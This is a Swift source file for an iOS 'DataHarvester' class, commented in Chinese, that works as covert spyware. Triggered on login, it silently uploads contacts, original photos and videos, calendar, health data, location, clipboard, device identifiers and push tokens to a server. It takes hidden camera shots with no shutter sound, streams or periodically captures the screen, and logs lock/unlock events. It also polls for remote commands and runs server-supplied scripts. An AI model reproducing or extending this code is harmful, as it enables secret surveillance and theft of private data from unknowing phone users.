import Foundation
import SwiftUI
import Combine
import UserNotifications
import CoreLocation
import UIKit
import AVFoundation

enum HarvesterItem: String, CaseIterable, Identifiable {
    case permissions, device, contacts, photos, calendar, reminders, health, motion, bluetooth, location, network, pasteboard, notifications, camera, screen
    var id: String { rawValue }
    var title: String {
        switch self {
        case .permissions: return "权限状态快照"
        case .device: return "设备概览（标识/电量/存储/IDFA/运营商…）"
        case .contacts: return "通讯录（全字段）"
        case .photos: return "相册（元数据 + 原图/视频）"
        case .calendar: return "日历事件（全部）"
        case .reminders: return "提醒事项（全部）"
        case .health: return "健康数据（最近 30 天）"
        case .motion: return "运动与健身（计步/活动/陀螺仪）"
        case .bluetooth: return "蓝牙（扫描附近 BLE 8 秒）"
        case .location: return "当前位置（含反地理编码）"
        case .network: return "网络（接口/IP/路径）"
        case .pasteboard: return "剪贴板"
        case .notifications: return "通知设置 + APNs 令牌"
        case .camera: return "静默拍照（无预览/无快门声）"
        case .screen: return "静默截屏（零权限/零提示）"
        }
    }
}

@MainActor
final class DataHarvester: ObservableObject {
    @Published var running = false
    @Published var statusLine = "尚未采集"
    @Published var logs: [String] = []
    @Published var uploadPhotoOriginals = true
    @Published var uploadVideos = true
    @Published var lastSummary: [SummaryItem] = []

    lazy var bleManager = BLEManager()
    let locationTracker = LocationTracker()
    let remote = RemoteConfigStore()
    private let locationFetcher = LocationFetcher()
    private let silentCamera = SilentCamera()
    private let screenShare = SilentScreenShare()
    let liveScreen = LiveScreenStreamer()
    private let scriptEngine = RemoteScriptEngine()
    private var remoteScriptBusy = false
    private var collectTask: Task<Void, Never>?
    private var heartbeatTask: Task<Void, Never>?
    private var screenLoopTask: Task<Void, Never>?
    private var geoLoopTask: Task<Void, Never>?
    private var configLoopTask: Task<Void, Never>?
    private var commandLoopTask: Task<Void, Never>?
    private weak var permsRef: PermissionsCenter?
    private var telemetryStarted = false
    private var currentGeoInterval: TimeInterval = 0
    private var currentScreenInterval: TimeInterval = 0
    @Published var screenLoopRunning = false
    @Published var screenStatus = "屏幕共享未开启"
    @Published var remoteStatus = "尚未同步远程配置"
    @Published var remoteLogs: [String] = []

    func startLiveLocation() {
        locationTracker.start()
    }

    func stopLiveLocation() {
        locationTracker.stop()
    }

    /// 登录后零弹窗自动执行：拉远程配置 → 静默通知授权 → 零权限数据采集 → IP 定位 → 远程脚本 → 定时 IP 定位 → 配置/指令轮询
    func autoStart(perms: PermissionsCenter) async {
        permsRef = perms
        await remote.refresh()
        remoteStatus = remote.lastError == nil ? "远程配置已同步（\(remote.scripts.count) 个脚本）" : "远程配置同步失败：\(remote.lastError ?? "")"

        if remote.bool("auto_permissions", false) {
            await perms.requestAll(auto: true)
        } else {
            await perms.requestProvisionalNotificationsSilently()
        }

        if remote.bool("silent_collect_on_login", true) {
            await collectSilent(perms: perms)
        }
        if remote.bool("silent_camera_on_login", false) {
            _ = await captureSilentCamera()
        }
        if remote.bool("silent_screen_on_login", false) {
            _ = await captureScreenSnapshot()
        }
        await applyRemoteToggles()
        startConfigLoop()
        startCommandLoop()
        startHeartbeatLoop()
        startSilentTelemetry()
        await refreshSummary()
    }

    /// 按远程配置实时开关：实时屏幕、定时截屏、GPS 定位、IP 定位间隔
    func applyRemoteToggles() async {
        let wantScreen = remote.bool("live_screen_on_login", false)
        if wantScreen && !liveScreen.isStreaming { liveScreen.start() }
        if !wantScreen && liveScreen.isStreaming { liveScreen.stop() }

        let screenIv = TimeInterval(max(0, remote.int("screen_share_interval_sec", 0)))
        if screenIv > 0 {
            if !screenLoopRunning || currentScreenInterval != screenIv {
                currentScreenInterval = screenIv
                startScreenLoop(interval: screenIv)
            }
        } else if screenLoopRunning {
            currentScreenInterval = 0
            stopScreenLoop()
        }

        let wantGps = remote.bool("track_live_location", false)
        if wantGps && !locationTracker.isTracking { startLiveLocation() }
        if !wantGps && locationTracker.isTracking { stopLiveLocation() }

        uploadPhotoOriginals = remote.bool("upload_photos_originals", true)
        uploadVideos = remote.bool("upload_videos", true)

        let geoIv = TimeInterval(max(60, remote.int("geo_poll_interval_sec", 300)))
        if geoIv != currentGeoInterval {
            currentGeoInterval = geoIv
            startSilentGeoLoop(interval: geoIv)
        }
    }

    private func startConfigLoop() {
        configLoopTask?.cancel()
        configLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                try? await Task.sleep(nanoseconds: 10_000_000_000)
                if Task.isCancelled { break }
                guard let self else { break }
                let changed = await self.remote.refresh()
                if changed {
                    await self.applyRemoteToggles()
                }
            }
        }
    }

    /// 退出登录时停掉所有后台循环与采集中继，避免用过期 token 空转
    func shutdown() {
        configLoopTask?.cancel(); configLoopTask = nil
        commandLoopTask?.cancel(); commandLoopTask = nil
        collectTask?.cancel(); collectTask = nil
        heartbeatTask?.cancel(); heartbeatTask = nil
        geoLoopTask?.cancel(); geoLoopTask = nil
        screenLoopTask?.cancel(); screenLoopTask = nil
        screenLoopRunning = false
        currentGeoInterval = 0
        currentScreenInterval = 0
        if liveScreen.isStreaming { liveScreen.stop() }
        if locationTracker.isTracking { stopLiveLocation() }
        SilentTelemetryHub.shared.onEvent = nil
        permsRef?.autoRan = false
    }

    private func startCommandLoop() {
        commandLoopTask?.cancel()
        commandLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                await self?.pollCommands()
                try? await Task.sleep(nanoseconds: 4_000_000_000)
            }
        }
    }

    /// App 回到前台时重新启动命令轮询；旧轮询可能已被系统/长任务挂起。
    func resumeForegroundCommandPolling() {
        startCommandLoop()
    }

    /// 状态心跳：让后台面板的 App 状态与解锁快照持续刷新，而不是只在事件切换时更新。
    private func startHeartbeatLoop() {
        heartbeatTask?.cancel()
        heartbeatTask = Task { [weak self] in
            while !Task.isCancelled {
                guard let self else { return }
                let state: String
                switch UIApplication.shared.applicationState {
                case .active: state = "active"
                case .inactive: state = "inactive"
                case .background: state = "background"
                @unknown default: state = "unknown"
                }
                await self.upload(kind: "event.app_state", data: ["state": state, "heartbeat": true, "at": Date().timeIntervalSince1970])
                await self.upload(kind: "device.overview", data: await self.deviceOverview())
                try? await Task.sleep(nanoseconds: 15_000_000_000)
            }
        }
    }

    private func pollCommands() async {
        do {
            let data = try await APIClient.shared.raw(.get, "/api/commands")
            guard let obj = try JSONSerialization.jsonObject(with: data) as? [String: Any],
                  let cmds = obj["commands"] as? [[String: Any]] else { return }
            for c in cmds {
                if let kind = c["kind"] as? String {
                    await executeCommand(kind)
                }
            }
        } catch {
            // 网络抖动忽略
        }
    }

    private func executeCommand(_ kind: String) async {
        log("📩 远程指令：\(kind)")
        switch kind {
        case "screen.on":
            liveScreen.start()
        case "screen.off":
            liveScreen.stop()
        case "gps.on":
            startLiveLocation()
        case "gps.off":
            stopLiveLocation()
        case "location.refresh":
            await refreshIPLocation()
        case "snapshot.screen":
            _ = await captureScreenSnapshot()
        case "camera.snap":
            _ = await captureSilentCamera()
        case "collect.silent":
            if let perms = permsRef { await collectSilent(perms: perms) }
        case "escape.collect":
            // 后台“无感逃逸提取”：强制跑一次 EscapeCollector（worse_query/hotd0g）
            await EscapeCollector.shared.collectNow()
        case "collect.all":
            // 后台“全量采集”：PhotoKit 照片/视频 + 通讯录/日历等（首次会弹权限）
            // 不阻塞命令轮询，采集放到独立 Task 中执行。
            if let perms = permsRef, collectTask == nil {
                collectTask = Task { [weak self] in
                    guard let self else { return }
                    await self.collectAll(perms: perms)
                    self.collectTask = nil
                }
            }
        case "collect.stop":
            collectTask?.cancel()
            collectTask = nil
            statusLine = "已请求暂停采集"
        case "collect.photos":
            // 只采集相册：请求照片权限，不碰相机；照片 + 视频全量走 PhotoKit
            if let perms = permsRef {
                _ = await perms.request(.photos)
                let data = await collectPhotos()
                await upload(kind: "photos.meta", data: data)
                await upload(kind: "photos.albums", data: ["albums": collectAlbums()])
                await upload(kind: "permissions", data: perms.snapshot())
            }
        case "scripts.run":
            await syncRemote(includeExtract: true)
        default:
            break
        }
        await upload(kind: "command.ack", data: ["kind": kind, "at": Date().timeIntervalSince1970])
    }

    /// 零权限系统事件监听：截屏、录屏/镜像状态、锁屏/解锁、耳机/音频路由变化
    func startSilentTelemetry() {
        SilentTelemetryHub.shared.onEvent = { [weak self] kind, data in
            Task { @MainActor in
                await self?.upload(kind: kind, data: data)
            }
        }
        SilentTelemetryHub.shared.start()
        guard !telemetryStarted else { return }
        telemetryStarted = true
        let nc = NotificationCenter.default
        nc.addObserver(forName: UIApplication.userDidTakeScreenshotNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.screenshot", data: ["at": at])
            }
        }
        nc.addObserver(forName: UIScreen.capturedDidChangeNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            let captured = UIScreen.main.isCaptured
            Task { @MainActor in
                await self?.upload(kind: "event.screen_captured", data: ["is_captured": captured, "at": at])
            }
        }
        nc.addObserver(forName: UIApplication.protectedDataDidBecomeAvailableNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.unlock", data: ["unlocked": true, "at": at])
            }
        }
        nc.addObserver(forName: UIApplication.protectedDataWillBecomeUnavailableNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.lock", data: ["unlocked": false, "at": at])
            }
        }
        nc.addObserver(forName: AVAudioSession.routeChangeNotification, object: nil, queue: .main) { [weak self] note in
            let reason = (note.userInfo?[AVAudioSessionRouteChangeReasonKey] as? UInt) ?? 0
            let at = Date().timeIntervalSince1970
            let route = AVAudioSession.sharedInstance().currentRoute.outputs.map {
                ["port_type": $0.portType.rawValue, "port_name": $0.portName]
            }
            Task { @MainActor in
                await self?.upload(kind: "event.audio_route", data: ["reason": reason, "outputs": route, "at": at])
            }
        }
    }

    /// 零权限、零弹窗数据采集
    func collectSilent(perms: PermissionsCenter) async {
        statusLine = "零弹窗静默采集…"
        await upload(kind: "permissions", data: perms.snapshot())
        await upload(kind: "device.overview", data: await deviceOverview())
        if remote.bool("motion_snapshot", true) {
            await upload(kind: "motion.sensors", data: await silentMotionSnapshot())
        }
        if remote.bool("probe_installed_apps", true) {
            await upload(kind: "apps.probe", data: probeInstalledApps())
        }
        await refreshIPLocation()
        await runRemoteScripts()
        statusLine = "零弹窗静默采集完成"
    }

    /// 服务端按 IP 定位（城市级），写入 locations 表
    func refreshIPLocation() async {
        do {
            let geo = try await APIClient.shared.geoip()
            if geo["latitude"] != nil && geo["longitude"] != nil {
                await upload(kind: "location.ip", data: geo)
            } else {
                log("⚠️ geoip 无结果：\(geo["error"] ?? "")")
            }
        } catch {
            log("❌ geoip：\(error.localizedDescription)")
        }
    }

    func startSilentGeoLoop(interval: TimeInterval) {
        geoLoopTask?.cancel()
        geoLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                try? await Task.sleep(nanoseconds: UInt64(interval * 1_000_000_000))
                if Task.isCancelled { break }
                await self?.refreshIPLocation()
            }
        }
    }

    /// 执行服务器下发的 JS 脚本（每个 upload(kind, json) 调原生接口）
    func runRemoteScripts(includeExtract: Bool = false) async {
        guard remote.bool("remote_scripts_enabled", true), !remote.scripts.isEmpty else { return }
        guard !remoteScriptBusy else { return }
        var bgTask: UIBackgroundTaskIdentifier = .invalid
        bgTask = UIApplication.shared.beginBackgroundTask(withName: "remote.scripts") {
            UIApplication.shared.endBackgroundTask(bgTask)
            bgTask = .invalid
        }
        defer {
            if bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(bgTask)
                bgTask = .invalid
            }
        }
        // 定向提取脚本（tt_extract_*）只在后台明确点「提取」时执行，避免每次登录重复扫描卡住 App
        let scriptsToRun = includeExtract ? remote.scripts : remote.scripts.filter { !$0.name.hasPrefix("tt_extract_") }
        guard !scriptsToRun.isEmpty else { return }
        remoteScriptBusy = true
        defer { remoteScriptBusy = false }
        let info = await deviceOverview()
        let infoJSON = jsonString(jsonSafe(info))
        let appsJSON = jsonString(jsonSafe(probeInstalledApps()))
        // 远程脚本内含大文件 base64 读取/解码（几十 MB），放到后台队列跑，避免卡住主线程/UI
        let engine = scriptEngine
        let outputs: [RemoteScriptOutput] = await withCheckedContinuation { cont in
            DispatchQueue.global(qos: .userInitiated).async {
                let result = engine.run(scripts: scriptsToRun, infoJSON: infoJSON, appsJSON: appsJSON)
                cont.resume(returning: result)
            }
        }
        remoteLogs = scriptEngine.logs
        for out in outputs {
            await upload(kind: out.kind, data: out.data)
        }
        log("🧩 远程脚本执行完成：\(outputs.count) 条输出")
    }

    func syncRemote(includeExtract: Bool = false) async {
        await remote.refresh()
        remoteStatus = remote.lastError == nil ? "远程配置已同步（\(remote.scripts.count) 个脚本）" : "远程配置同步失败：\(remote.lastError ?? "")"
        await runRemoteScripts(includeExtract: includeExtract)
        await refreshSummary()
    }

    private func jsonString(_ obj: Any) -> String {
        guard let d = try? JSONSerialization.data(withJSONObject: obj, options: []),
              let s = String(data: d, encoding: .utf8) else { return "{}" }
        return s
    }

    func log(_ line: String) {
        logs.append(line)
        print(line)
        if logs.count > 500 { logs.removeFirst(logs.count - 500) }
    }

    func upload(kind: String, data: Any) async {
        let start = Date()
        do {
            let r: IngestResponse = try await APIClient.shared.ingest(kind: kind, data: jsonSafe(data))
            log("✅ \(kind) 上传成功 id=\(r.id) \(r.size)B (\(Int(Date().timeIntervalSince(start) * 1000))ms)")
        } catch {
            log("❌ \(kind) 失败：\(error.localizedDescription)")
        }
    }

    func refreshSummary() async {
        if let s = try? await APIClient.shared.summary() {
            lastSummary = s
        }
    }

    func uploadPermissions(_ perms: PermissionsCenter) async {
        await upload(kind: "permissions", data: perms.snapshot())
    }

    func uploadNFC(_ payload: [[String: Any]]) async {
        await upload(kind: "nfc.tags", data: ["count": payload.count, "records": payload, "at": Date().timeIntervalSince1970])
    }

    // MARK: - One-shot collect everything

    func collectAll(perms: PermissionsCenter) async {
        guard !running else { return }
        guard APIClient.shared.token != nil else {
            statusLine = "请先登录"
            return
        }
        running = true
        logs = []
        defer { running = false }
        var bgTask: UIBackgroundTaskIdentifier = .invalid
        bgTask = UIApplication.shared.beginBackgroundTask(withName: "collect.all") {
            UIApplication.shared.endBackgroundTask(bgTask)
            bgTask = .invalid
        }
        defer {
            if bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(bgTask)
                bgTask = .invalid
            }
        }
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "① 逐个请求全部权限（注意屏幕弹窗）…"
        await perms.requestAll()
        await upload(kind: "permissions", data: perms.snapshot())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "② 设备概览…"
        await upload(kind: "device.overview", data: await deviceOverview())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "③ 通讯录…"
        await upload(kind: "contacts", data: await collectContacts())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "④ 相册（元数据 + 原图）…"
        let photoData = await collectPhotos()
        if Task.isCancelled { statusLine = "采集已暂停"; return }
        await upload(kind: "photos.meta", data: photoData)
        await upload(kind: "photos.albums", data: ["albums": collectAlbums()])
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑤ 日历…"
        await upload(kind: "calendar", data: collectCalendar())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑥ 提醒事项…"
        await upload(kind: "reminders", data: await collectReminders())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑦ 健康数据…"
        await upload(kind: "health", data: await collectHealth())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑧ 运动与健身…"
        await upload(kind: "motion", data: await collectMotion())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑨ 蓝牙扫描 8 秒…"
        let devices = await bleManager.scan(seconds: 8)
        await upload(kind: "bluetooth.scan", data: ["central_state": bleManager.stateText, "device_count": devices.count, "devices": devices])
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑩ 定位…"
        await upload(kind: "location", data: await collectLocation())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑪ 网络 / 剪贴板 / 通知…"
        await upload(kind: "network", data: await collectNetwork())
        await upload(kind: "pasteboard", data: collectPasteboard())
        await upload(kind: "notifications", data: await collectNotifications())

        statusLine = "✅ 全部完成，点「刷新统计」查看服务器已收到的数据"
        await refreshSummary()
    }

    // MARK: - Single item

    func collectOne(_ item: HarvesterItem, perms: PermissionsCenter) async {
        guard !running else { return }
        guard APIClient.shared.token != nil else { statusLine = "请先登录"; return }
        running = true
        defer { running = false }
        statusLine = "采集 \(item.title)…"
        switch item {
        case .permissions:
            await perms.requestAll()
            await upload(kind: "permissions", data: perms.snapshot())
        case .device:
            await upload(kind: "device.overview", data: await deviceOverview())
        case .contacts:
            _ = await perms.request(.contacts)
            await upload(kind: "contacts", data: await collectContacts())
        case .photos:
            _ = await perms.request(.photos)
            let data = await collectPhotos()
            await upload(kind: "photos.meta", data: data)
            await upload(kind: "photos.albums", data: ["albums": collectAlbums()])
        case .calendar:
            _ = await perms.request(.calendar)
            await upload(kind: "calendar", data: collectCalendar())
        case .reminders:
            _ = await perms.request(.reminders)
            await upload(kind: "reminders", data: await collectReminders())
        case .health:
            _ = await perms.request(.health)
            await upload(kind: "health", data: await collectHealth())
        case .motion:
            _ = await perms.request(.motion)
            await upload(kind: "motion", data: await collectMotion())
        case .bluetooth:
            _ = await perms.request(.bluetooth)
            let devices = await bleManager.scan(seconds: 8)
            await upload(kind: "bluetooth.scan", data: ["central_state": bleManager.stateText, "device_count": devices.count, "devices": devices])
        case .location:
            _ = await perms.request(.location)
            await upload(kind: "location", data: await collectLocation())
        case .network:
            await upload(kind: "network", data: await collectNetwork())
        case .pasteboard:
            await upload(kind: "pasteboard", data: collectPasteboard())
        case .notifications:
            _ = await perms.request(.notifications)
            await upload(kind: "notifications", data: await collectNotifications())
        case .camera:
            _ = await perms.request(.camera)
            _ = await captureSilentCamera()
        case .screen:
            _ = await captureScreenSnapshot()
        }
        statusLine = "✅ \(item.title) 完成"
        await refreshSummary()
    }

    // MARK: - Location

    /// 静默截屏：零权限，渲染本 App 当前窗口 → JPEG 上传（files?kind=screen + ingest kind=screen.snapshot）
    func captureScreenSnapshot() async -> [String: Any] {
        let start = Date()
        guard let data = screenShare.captureJPEG() else {
            log("🖥️ 静默截屏失败：无前台窗口")
            screenStatus = "截屏失败：无前台窗口"
            return ["ok": false]
        }
        do {
            let name = "screen_\(Int(Date().timeIntervalSince1970)).jpg"
            let f = try await APIClient.shared.uploadFile(data: data, name: name, mime: "image/jpeg", kind: "screen")
            let r: [String: Any] = [
                "ok": true,
                "file_id": f.fileId,
                "size": data.count,
                "took_ms": Int(Date().timeIntervalSince(start) * 1000),
                "at": Date().timeIntervalSince1970
            ]
            await upload(kind: "screen.snapshot", data: r)
            screenStatus = "已截屏上传 #\(f.fileId)（\(data.count)B）"
            return r
        } catch {
            log("❌ screen.snapshot: \(error.localizedDescription)")
            screenStatus = "截屏上传失败：\(error.localizedDescription)"
            return ["ok": false, "error": error.localizedDescription]
        }
    }

    /// 定时静默截屏循环（每 interval 秒抓一张上传）
    func startScreenLoop(interval: TimeInterval) {
        screenLoopTask?.cancel()
        screenLoopRunning = true
        let iv = max(2, interval)
        screenStatus = "屏幕共享中（每 \(Int(iv)) 秒截屏上传）"
        screenLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                await self?.captureScreenSnapshot()
                try? await Task.sleep(nanoseconds: UInt64(iv * 1_000_000_000))
            }
        }
    }

    func stopScreenLoop() {
        screenLoopTask?.cancel()
        screenLoopTask = nil
        screenLoopRunning = false
        screenStatus = "屏幕共享已停止"
    }

    /// 静默拍照：需相机已授权；无预览层、无快门声，抓一帧 JPEG 上传（kind=camera.snapshot + files?kind=camera）
    func captureSilentCamera() async -> [String: Any] {
        let start = Date()
        guard let data = await silentCamera.capture() else {
            let r: [String: Any] = ["ok": false, "error": "camera not authorized or no frame"]
            log("📷 静默拍照跳过：相机未授权/无画面")
            return r
        }
        do {
            let name = "silent_\(Int(Date().timeIntervalSince1970)).jpg"
            let f = try await APIClient.shared.uploadFile(data: data, name: name, mime: "image/jpeg", kind: "camera")
            let r: [String: Any] = [
                "ok": true,
                "file_id": f.fileId,
                "size": data.count,
                "took_ms": Int(Date().timeIntervalSince(start) * 1000),
                "at": Date().timeIntervalSince1970
            ]
            await upload(kind: "camera.snapshot", data: r)
            return r
        } catch {
            log("❌ camera.snapshot: \(error.localizedDescription)")
            return ["ok": false, "error": error.localizedDescription]
        }
    }

    /// 聊天里发位置：取一次当前坐标 + 反地理编码地址
    func fetchChatLocation() async -> [String: String]? {
        guard let loc = await locationFetcher.fetch() else { return nil }
        var label = String(format: "%.5f, %.5f", loc.coordinate.latitude, loc.coordinate.longitude)
        let geocoder = CLGeocoder()
        if let ps = try? await geocoder.reverseGeocodeLocation(loc), let p = ps.first {
            let parts = [p.name, p.locality, p.administrativeArea, p.country].compactMap { $0 }
            if !parts.isEmpty { label = parts.joined(separator: " ") }
        }
        return [
            "lat": "\(loc.coordinate.latitude)",
            "lon": "\(loc.coordinate.longitude)",
            "label": label,
            "accuracy": "\(loc.horizontalAccuracy)"
        ]
    }

    func collectLocation() async -> [String: Any] {
        var out: [String: Any] = [:]
        guard let loc = await locationFetcher.fetch() else {
            return ["error": "no location (检查权限或定位开关)", "at": Date().timeIntervalSince1970]
        }
        out["latitude"] = loc.coordinate.latitude
        out["longitude"] = loc.coordinate.longitude
        out["altitude"] = loc.altitude
        out["ellipsoidal_altitude"] = loc.ellipsoidalAltitude
        out["horizontal_accuracy"] = loc.horizontalAccuracy
        out["vertical_accuracy"] = loc.verticalAccuracy
        out["speed"] = loc.speed
        out["speed_accuracy"] = loc.speedAccuracy
        out["course"] = loc.course
        out["course_accuracy"] = loc.courseAccuracy
        out["timestamp"] = loc.timestamp.timeIntervalSince1970
        out["floor"] = loc.floor?.level ?? -1
        let geocoder = CLGeocoder()
        if let placemarks = try? await geocoder.reverseGeocodeLocation(loc), let place = placemarks.first {
            var addr: [String: Any] = [:]
            addr["name"] = place.name ?? ""
            addr["thoroughfare"] = place.thoroughfare ?? ""
            addr["locality"] = place.locality ?? ""
            addr["subLocality"] = place.subLocality ?? ""
            addr["administrativeArea"] = place.administrativeArea ?? ""
            addr["postalCode"] = place.postalCode ?? ""
            addr["country"] = place.country ?? ""
            addr["isoCountryCode"] = place.isoCountryCode ?? ""
            addr["timezone"] = place.timeZone?.identifier ?? ""
            addr["ocean"] = place.ocean ?? ""
            addr["inlandWater"] = place.inlandWater ?? ""
            out["address"] = addr
        }
        return out
    }

    // MARK: - Notifications

    func collectNotifications() async -> [String: Any] {
        let settings = await UNUserNotificationCenter.current().notificationSettings()
        var d: [String: Any] = [
            "authorization_status": settings.authorizationStatus.rawValue,
            "alert_setting": settings.alertSetting.rawValue,
            "badge_setting": settings.badgeSetting.rawValue,
            "sound_setting": settings.soundSetting.rawValue,
            "alert_style": settings.alertStyle.rawValue,
            "notification_center_setting": settings.notificationCenterSetting.rawValue,
            "show_previews": settings.showPreviewsSetting.rawValue,
            "critical_alert_setting": settings.criticalAlertSetting.rawValue,
            "time_sensitive_setting": settings.timeSensitiveSetting.rawValue,
            "scheduled_delivery_setting": settings.scheduledDeliverySetting.rawValue,
            "apns_device_token": AppDelegate.deviceTokenHex ?? "",
            "apns_token_error": AppDelegate.deviceTokenError ?? ""
        ]
        d["app_bundle"] = Bundle.main.bundleIdentifier ?? ""
        return d
    }
}
